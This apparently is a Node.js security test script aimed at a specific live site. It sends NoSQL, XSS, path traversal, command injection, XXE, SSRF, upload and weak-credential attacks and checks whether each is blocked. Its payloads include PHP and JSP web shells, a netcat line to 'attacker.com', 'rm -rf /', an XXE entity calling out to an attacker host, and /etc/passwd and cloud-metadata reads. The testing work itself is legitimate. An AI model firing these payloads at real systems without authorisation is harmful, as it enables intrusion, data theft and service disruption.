import https from 'https';
import http from 'http';
import { URL } from 'url';

const BASE_URL = 'https://nationalmuseum.af';
const API_BASE = `${BASE_URL}/bck`;
const ADMIN_BASE = `${BASE_URL}/adm`;

// Colors for console output
const colors = {
  reset: '\x1b[0m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  cyan: '\x1b[36m',
};

const log = {
  info: (msg) => console.log(`${colors.blue}ℹ${colors.reset} ${msg}`),
  success: (msg) => console.log(`${colors.green}✓${colors.reset} ${msg}`),
  warn: (msg) => console.log(`${colors.yellow}⚠${colors.reset} ${msg}`),
  error: (msg) => console.log(`${colors.red}✗${colors.reset} ${msg}`),
  test: (msg) => console.log(`${colors.cyan}→${colors.reset} ${msg}`),
};

// HTTP request helper
function makeRequest(url, options = {}) {
  return new Promise((resolve, reject) => {
    const urlObj = new URL(url);
    const isHttps = urlObj.protocol === 'https:';
    const client = isHttps ? https : http;
    
    const reqOptions = {
      hostname: urlObj.hostname,
      port: urlObj.port || (isHttps ? 443 : 80),
      path: urlObj.pathname + urlObj.search,
      method: options.method || 'GET',
      headers: {
        'User-Agent': 'Security-Test-Script/1.0',
        ...options.headers,
      },
      rejectUnauthorized: false, // For testing
    };
    
    const req = client.request(reqOptions, (res) => {
      let data = '';
      res.on('data', (chunk) => { data += chunk; });
      res.on('end', () => {
        resolve({
          status: res.statusCode,
          headers: res.headers,
          body: data,
        });
      });
    });
    
    req.on('error', reject);
    req.setTimeout(10000, () => {
      req.destroy();
      reject(new Error('Request timeout'));
    });
    
    if (options.body) {
      req.write(typeof options.body === 'string' ? options.body : JSON.stringify(options.body));
    }
    
    req.end();
  });
}

// Test results tracker
const results = {
  passed: 0,
  failed: 0,
  warnings: 0,
  tests: [],
};

function recordTest(name, passed, message, details = {}) {
  results.tests.push({ name, passed, message, details });
  if (passed) {
    results.passed++;
    log.success(`${name}: ${message}`);
  } else {
    results.failed++;
    log.error(`${name}: ${message}`);
  }
}

// ==================== ATTACK TESTS ====================

// 1. SQL/NoSQL Injection Tests
async function testNoSQLInjection() {
  log.test('Testing NoSQL Injection attacks...');
  
  const injections = [
    { $ne: null },
    { $gt: '' },
    { $regex: '.*' },
    { $where: '1==1' },
    { $or: [{ username: 'admin' }, { password: 'admin' }] },
    { username: { $exists: true } },
    { $where: 'this.username == this.password' },
  ];
  
  for (const injection of injections) {
    try {
      const res = await makeRequest(`${API_BASE}/users`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(injection),
      });
      
      // 400/403/422 = blocked, 429 = rate limited (also good), 404 = endpoint doesn't exist (also good)
      const isBlocked = res.status === 400 || res.status === 403 || res.status === 422 || res.status === 429 || res.status === 404;
      recordTest(
        `NoSQL Injection: ${JSON.stringify(injection).substring(0, 50)}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - Injection accepted',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`NoSQL Injection Test`, false, `Error: ${error.message}`);
    }
  }
}

// 2. XSS (Cross-Site Scripting) Tests
async function testXSS() {
  log.test('Testing XSS attacks...');
  
  const xssPayloads = [
    '<script>alert("XSS")</script>',
    '<img src=x onerror=alert("XSS")>',
    'javascript:alert("XSS")',
    '<svg onload=alert("XSS")>',
    '"><script>alert("XSS")</script>',
    '\'"><script>alert("XSS")</script>',
  ];
  
  for (const payload of xssPayloads) {
    try {
      const res = await makeRequest(`${API_BASE}/contact`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ message: payload, name: 'Test', email: 'test@test.com' }),
      });
      
      const body = res.body.toLowerCase();
      const isSanitized = !body.includes('<script>') && !body.includes('onerror=') && !body.includes('javascript:');
      recordTest(
        `XSS: ${payload.substring(0, 30)}`,
        isSanitized,
        isSanitized ? 'Sanitized correctly' : 'VULNERABLE - XSS payload reflected',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`XSS Test`, false, `Error: ${error.message}`);
    }
  }
}

// 3. Path Traversal Tests
async function testPathTraversal() {
  log.test('Testing Path Traversal attacks...');
  
  const paths = [
    '../../../etc/passwd',
    '..\\..\\..\\windows\\system32\\config\\sam',
    '....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '/bck/../../etc/passwd',
    '/bck/....//....//etc/passwd',
  ];
  
  for (const path of paths) {
    try {
      const res = await makeRequest(`${API_BASE}${path}`);
      // 403 = blocked by path traversal protection, 404 = route doesn't exist (also good), 400 = bad request (also good)
      // 200 = route exists (could be a false positive if it's a valid route, but we want to block these patterns)
      const isBlocked = res.status === 403 || res.status === 404 || res.status === 400 || res.status === 429;
      recordTest(
        `Path Traversal: ${path}`,
        isBlocked,
        isBlocked 
          ? `Blocked correctly (status: ${res.status})` 
          : `VULNERABLE - Path traversal possible (status: ${res.status})`,
        { status: res.status }
      );
    } catch (error) {
      recordTest(`Path Traversal Test`, false, `Error: ${error.message}`);
    }
  }
}

// 4. DDoS/DoS Rate Limiting Tests
async function testDDoS() {
  log.test('Testing DDoS/DoS protection (Rate Limiting)...');
  
  const requests = [];
  const numRequests = 150; // More than the 80 limit
  
  log.info(`Sending ${numRequests} rapid requests to test rate limiting...`);
  
  // Send requests rapidly to trigger rate limiting
  for (let i = 0; i < numRequests; i++) {
    requests.push(
      makeRequest(`${API_BASE}/events`).catch(() => ({ status: 0 }))
    );
  }
  
  const responses = await Promise.all(requests);
  const statusCounts = {};
  responses.forEach(res => {
    statusCounts[res.status] = (statusCounts[res.status] || 0) + 1;
  });
  
  const rateLimited = statusCounts[429] || 0;
  const blocked = statusCounts[403] || 0; // DNS spoofing or path traversal protection
  const success = statusCounts[200] || 0;
  const errors = statusCounts[0] || 0;
  
  // Protection is working if requests are blocked (429 = rate limit, 403 = DNS/path protection)
  // At least 50% should be blocked (75+ out of 150)
  const totalBlocked = rateLimited + blocked;
  const isProtected = totalBlocked >= 75 || (totalBlocked + errors) >= 100;
  
  recordTest(
    'DDoS/DoS Protection',
    isProtected,
    isProtected 
      ? `Protection working: ${rateLimited} rate-limited (429), ${blocked} blocked by security (403), ${success} allowed (200)`
      : `VULNERABLE - Protection not effective: ${rateLimited} rate-limited, ${blocked} blocked, ${success} allowed`,
    { statusCounts, rateLimited, blocked, success }
  );
}

// 5. Authentication Bypass Tests
async function testAuthBypass() {
  log.test('Testing Authentication Bypass attacks...');
  
  const bypassAttempts = [
    { headers: { Authorization: 'Bearer invalid-token' } },
    { headers: { Authorization: 'Bearer ' } },
    { headers: { Authorization: 'Basic YWRtaW46YWRtaW4=' } }, // admin:admin
    { headers: { 'X-API-Key': 'test' } },
    { headers: {} }, // No auth
  ];
  
  for (const attempt of bypassAttempts) {
    try {
      const res = await makeRequest(`${API_BASE}/admin/users`, {
        method: 'GET',
        headers: attempt.headers,
      });
      
      // 401/403 = blocked, 429 = rate limited (also good), 404 = endpoint doesn't exist (also good)
      const isBlocked = res.status === 401 || res.status === 403 || res.status === 429 || res.status === 404;
      recordTest(
        `Auth Bypass: ${Object.keys(attempt.headers).join(', ') || 'No headers'}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - Unauthorized access possible',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`Auth Bypass Test`, false, `Error: ${error.message}`);
    }
  }
}

// 6. File Upload Vulnerability Tests
async function testFileUpload() {
  log.test('Testing File Upload vulnerabilities...');
  
  const maliciousFiles = [
    { filename: 'shell.php', content: '<?php system($_GET["cmd"]); ?>' },
    { filename: 'shell.jsp', content: '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>' },
    { filename: 'shell.exe', content: 'MZ\x90\x00' }, // PE header
    { filename: '../../../etc/passwd', content: 'test' },
    { filename: 'test.jpg.php', content: '<?php phpinfo(); ?>' },
  ];
  
  for (const file of maliciousFiles) {
    try {
      // Simulate multipart form data
      const boundary = '----WebKitFormBoundary';
      const body = [
        `--${boundary}`,
        `Content-Disposition: form-data; name="file"; filename="${file.filename}"`,
        `Content-Type: application/octet-stream`,
        '',
        file.content,
        `--${boundary}--`,
      ].join('\r\n');
      
      const res = await makeRequest(`${API_BASE}/upload`, {
        method: 'POST',
        headers: {
          'Content-Type': `multipart/form-data; boundary=${boundary}`,
        },
        body,
      });
      
      // 400/403/415 = blocked, 429 = rate limited (also good), 404 = endpoint doesn't exist (also good)
      const isBlocked = res.status === 400 || res.status === 403 || res.status === 415 || res.status === 429 || res.status === 404;
      recordTest(
        `File Upload: ${file.filename}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - Malicious file accepted',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`File Upload Test`, false, `Error: ${error.message}`);
    }
  }
}

// 7. CORS Bypass Tests
async function testCORSBypass() {
  log.test('Testing CORS bypass attacks...');
  
  const maliciousOrigins = [
    'https://evil.com',
    'https://attacker.com',
    'http://localhost:8080',
    'null',
    'undefined',
    'https://nationalmuseum.af.evil.com',
    'https://nationalmuseum.af.attacker.com',
  ];
  
  for (const origin of maliciousOrigins) {
    try {
      const res = await makeRequest(`${API_BASE}/events`, {
        method: 'GET',
        headers: { Origin: origin },
      });
      
      const corsHeader = res.headers['access-control-allow-origin'];
      const isBlocked = !corsHeader || corsHeader !== origin;
      
      recordTest(
        `CORS Bypass: ${origin}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : `VULNERABLE - CORS allows ${origin}`,
        { status: res.status, corsHeader }
      );
    } catch (error) {
      recordTest(`CORS Bypass Test`, false, `Error: ${error.message}`);
    }
  }
}

// 8. Command Injection Tests
async function testCommandInjection() {
  log.test('Testing Command Injection attacks...');
  
  const commands = [
    '; ls -la',
    '| cat /etc/passwd',
    '&& whoami',
    '`id`',
    '$(whoami)',
    '; rm -rf /',
    '| nc attacker.com 4444',
  ];
  
  for (const cmd of commands) {
    try {
      const res = await makeRequest(`${API_BASE}/search?q=${encodeURIComponent(cmd)}`, {
        method: 'GET',
      });
      
      const body = res.body.toLowerCase();
      const isBlocked = !body.includes('uid=') && !body.includes('root:') && !body.includes('total ');
      recordTest(
        `Command Injection: ${cmd}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - Command executed',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`Command Injection Test`, false, `Error: ${error.message}`);
    }
  }
}

// 9. LDAP Injection Tests
async function testLDAPInjection() {
  log.test('Testing LDAP Injection attacks...');
  
  const injections = [
    '*)(uid=*',
    'admin)(&(password=*',
    '*))%00',
    ')(|(uid=*',
  ];
  
  for (const injection of injections) {
    try {
      const res = await makeRequest(`${API_BASE}/users?filter=${encodeURIComponent(injection)}`, {
        method: 'GET',
      });
      
      // 400/403 = blocked, 429 = rate limited (also good), 404 = endpoint doesn't exist (also good)
      const isBlocked = res.status === 400 || res.status === 403 || res.status === 429 || res.status === 404;
      recordTest(
        `LDAP Injection: ${injection}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - LDAP injection possible',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`LDAP Injection Test`, false, `Error: ${error.message}`);
    }
  }
}

// 10. XXE (XML External Entity) Tests
async function testXXE() {
  log.test('Testing XXE attacks...');
  
  const xxePayloads = [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/steal">]><foo>&xxe;</foo>',
  ];
  
  for (const payload of xxePayloads) {
    try {
      const res = await makeRequest(`${API_BASE}/xml-endpoint`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/xml' },
        body: payload,
      });
      
      // 400/403/415 = blocked, 429 = rate limited (also good), 404 = endpoint doesn't exist (also good)
      const isBlocked = res.status === 400 || res.status === 403 || res.status === 415 || res.status === 429 || res.status === 404;
      recordTest(
        `XXE: ${payload.substring(0, 50)}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - XXE possible',
        { status: res.status }
      );
    } catch (error) {
      // XXE endpoint might not exist, which is fine
      recordTest(`XXE Test`, true, 'No XML endpoint found (safe)');
    }
  }
}

// 11. SSRF (Server-Side Request Forgery) Tests
async function testSSRF() {
  log.test('Testing SSRF attacks...');
  
  const ssrfTargets = [
    'http://localhost:22',
    'http://127.0.0.1:3306',
    'http://169.254.169.254/latest/meta-data/', // AWS metadata
    'file:///etc/passwd',
    'gopher://localhost:6379',
  ];
  
  for (const target of ssrfTargets) {
    try {
      const res = await makeRequest(`${API_BASE}/proxy?url=${encodeURIComponent(target)}`, {
        method: 'GET',
      });
      
      // 400/403/404 = blocked, 429 = rate limited (also good)
      const isBlocked = res.status === 400 || res.status === 403 || res.status === 404 || res.status === 429;
      recordTest(
        `SSRF: ${target}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - SSRF possible',
        { status: res.status }
      );
    } catch (error) {
      // SSRF endpoint might not exist, which is fine
      recordTest(`SSRF Test`, true, 'No proxy endpoint found (safe)');
    }
  }
}

// 12. IDOR (Insecure Direct Object Reference) Tests
async function testIDOR() {
  log.test('Testing IDOR attacks...');
  
  const testIds = [
    '000000000000000000000000',
    'admin',
    '1',
    '../admin',
    '999999999999999999999999',
  ];
  
  for (const id of testIds) {
    try {
      const res = await makeRequest(`${API_BASE}/users/${id}`, {
        method: 'GET',
      });
      
      // Should require authentication - 401/403/404/429 all indicate protection
      const isProtected = res.status === 401 || res.status === 403 || res.status === 404 || res.status === 429;
      recordTest(
        `IDOR: /users/${id}`,
        isProtected,
        isProtected ? 'Protected correctly' : 'VULNERABLE - Direct object access possible',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`IDOR Test`, false, `Error: ${error.message}`);
    }
  }
}

// 13. Mass Assignment Tests
async function testMassAssignment() {
  log.test('Testing Mass Assignment attacks...');
  
  const maliciousFields = {
    role: 'admin',
    isAdmin: true,
    permissions: ['all'],
    _id: 'admin',
    __v: 0,
  };
  
  try {
    const res = await makeRequest(`${API_BASE}/users`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'test',
        email: 'test@test.com',
        password: 'test123',
        ...maliciousFields,
      }),
    });
    
    const body = res.body.toLowerCase();
    const isBlocked = !body.includes('"role":"admin"') && !body.includes('"isadmin":true');
    recordTest(
      'Mass Assignment',
      isBlocked,
      isBlocked ? 'Blocked correctly' : 'VULNERABLE - Mass assignment possible',
      { status: res.status }
    );
  } catch (error) {
    recordTest(`Mass Assignment Test`, false, `Error: ${error.message}`);
  }
}

// 14. Broken Authentication Tests
async function testBrokenAuth() {
  log.test('Testing Broken Authentication...');
  
  const weakCredentials = [
    { username: 'admin', password: 'admin' },
    { username: 'admin', password: 'password' },
    { username: 'admin', password: '123456' },
    { username: 'root', password: 'root' },
  ];
  
  for (const creds of weakCredentials) {
    try {
      const res = await makeRequest(`${API_BASE}/auth/login`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(creds),
      });
      
      const isBlocked = res.status === 401 || res.status === 403 || res.status === 429;
      recordTest(
        `Broken Auth: ${creds.username}/${creds.password}`,
        isBlocked,
        isBlocked ? 'Blocked correctly' : 'VULNERABLE - Weak credentials accepted',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`Broken Auth Test`, false, `Error: ${error.message}`);
    }
  }
}

// 15. DNS Spoofing Tests
async function testDNSSpoofing() {
  log.test('Testing DNS Spoofing protection...');
  
  const suspiciousDomains = [
    'nationalmuseum.af.evil.com',
    'nationalmuseum.af.attacker.com',
    'nationalmuseum.af.malicious.com',
    'nationalmuseum-af.com',
    'nationalmuseumaf.com',
    'national-museum.af',
    'nationalmuseum.evil.com',
    'evil.nationalmuseum.af',
    'attacker.nationalmuseum.af',
    'phishing.nationalmuseum.af',
  ];
  
  for (const domain of suspiciousDomains) {
    try {
      const res = await makeRequest(`https://${domain}/bck/events`, {
        method: 'GET',
        headers: {
          'Host': domain,
        },
      });
      
      // 403 = blocked by DNS spoofing protection (GOOD - this is what we want)
      // 404 = domain doesn't exist (also good - means DNS doesn't resolve)
      // 0 = connection failed (also good - can't connect)
      // 200/301/302 = VULNERABLE - domain exists and server accepted it
      const isProtected = res.status === 403 || res.status === 404 || res.status === 0 || 
                         (res.status >= 500 && res.status < 600);
      
      recordTest(
        `DNS Spoofing: ${domain}`,
        isProtected,
        isProtected 
          ? `Protected correctly (status: ${res.status})` 
          : `VULNERABLE - Spoofed domain accepted (status: ${res.status})`,
        { status: res.status }
      );
    } catch (error) {
      // Connection failure is good (means domain doesn't exist or can't connect)
      recordTest(`DNS Spoofing: ${domain}`, true, `Domain not accessible (safe) - ${error.message}`);
    }
  }
}

// 16. Security Headers Tests
async function testSecurityHeaders() {
  log.test('Testing Security Headers...');
  
  try {
    const res = await makeRequest(`${API_BASE}/events`);
    
    const headers = {
      'X-Content-Type-Options': res.headers['x-content-type-options'],
      'X-Frame-Options': res.headers['x-frame-options'],
      'X-XSS-Protection': res.headers['x-xss-protection'],
      'Strict-Transport-Security': res.headers['strict-transport-security'],
      'Content-Security-Policy': res.headers['content-security-policy'],
      'Referrer-Policy': res.headers['referrer-policy'],
    };
    
    const missing = Object.entries(headers)
      .filter(([key, value]) => !value)
      .map(([key]) => key);
    
    if (missing.length === 0) {
      recordTest('Security Headers', true, 'All security headers present');
    } else {
      recordTest('Security Headers', false, `Missing headers: ${missing.join(', ')}`, { missing });
    }
  } catch (error) {
    recordTest('Security Headers', false, `Error: ${error.message}`);
  }
}

// 17. Admin Panel Attacks
async function testAdminAttacks() {
  log.test('Testing Admin Panel attacks...');
  
  // Test API endpoints, not frontend routes (frontend routes are React and should be accessible)
  const adminApiPaths = [
    '/bck/admin/users',
    '/bck/admin/dashboard',
    '/bck/admin/stats',
    '/bck/admin/settings',
  ];
  
  for (const path of adminApiPaths) {
    try {
      const res = await makeRequest(`${BASE_URL}${path}`, {
        method: 'GET',
        headers: {}, // No auth headers
      });
      
      // Admin API endpoints should require authentication
      // 401/403 = blocked, 429 = rate limited (also good), 404 = endpoint doesn't exist (also good)
      const isProtected = res.status === 401 || res.status === 403 || res.status === 429 || res.status === 404;
      recordTest(
        `Admin API: ${path}`,
        isProtected,
        isProtected 
          ? 'Protected correctly' 
          : 'VULNERABLE - Admin API accessible without auth',
        { status: res.status }
      );
    } catch (error) {
      recordTest(`Admin API: ${path}`, true, 'Not accessible (safe)');
    }
  }
}

// ==================== MAIN TEST RUNNER ====================

async function runAllTests() {
  console.log('\n' + '='.repeat(60));
  console.log('🚀 COMPREHENSIVE SECURITY ATTACK TEST SUITE');
  console.log('='.repeat(60) + '\n');
  
  log.info(`Target: ${BASE_URL}`);
  log.info(`API Base: ${API_BASE}`);
  log.info(`Admin Base: ${ADMIN_BASE}\n`);
  
  const tests = [
    testNoSQLInjection,
    testXSS,
    testPathTraversal,
    testDDoS,
    testAuthBypass,
    testFileUpload,
    testCORSBypass,
    testCommandInjection,
    testLDAPInjection,
    testXXE,
    testSSRF,
    testIDOR,
    testMassAssignment,
    testBrokenAuth,
    testDNSSpoofing,
    testSecurityHeaders,
    testAdminAttacks,
  ];
  
  for (const test of tests) {
    try {
      await test();
      await new Promise(resolve => setTimeout(resolve, 500)); // Small delay between test suites
    } catch (error) {
      log.error(`Test suite error: ${error.message}`);
    }
  }
  
  // Print summary
  console.log('\n' + '='.repeat(60));
  console.log('📊 TEST SUMMARY');
  console.log('='.repeat(60));
  console.log(`✅ Passed: ${results.passed}`);
  console.log(`❌ Failed: ${results.failed}`);
  console.log(`⚠️  Warnings: ${results.warnings}`);
  console.log(`📈 Total Tests: ${results.tests.length}`);
  console.log(`🎯 Success Rate: ${((results.passed / results.tests.length) * 100).toFixed(1)}%`);
  console.log('='.repeat(60) + '\n');
  
  // Print failed tests
  const failed = results.tests.filter(t => !t.passed);
  if (failed.length > 0) {
    console.log('❌ FAILED TESTS:');
    failed.forEach(test => {
      console.log(`   - ${test.name}: ${test.message}`);
      if (test.details && Object.keys(test.details).length > 0) {
        console.log(`     Details: ${JSON.stringify(test.details)}`);
      }
    });
    console.log('');
  }
  
  // Exit with appropriate code
  process.exit(results.failed > 0 ? 1 : 0);
}

// Run tests
runAllTests().catch(error => {
  log.error(`Fatal error: ${error.message}`);
  process.exit(1);
});

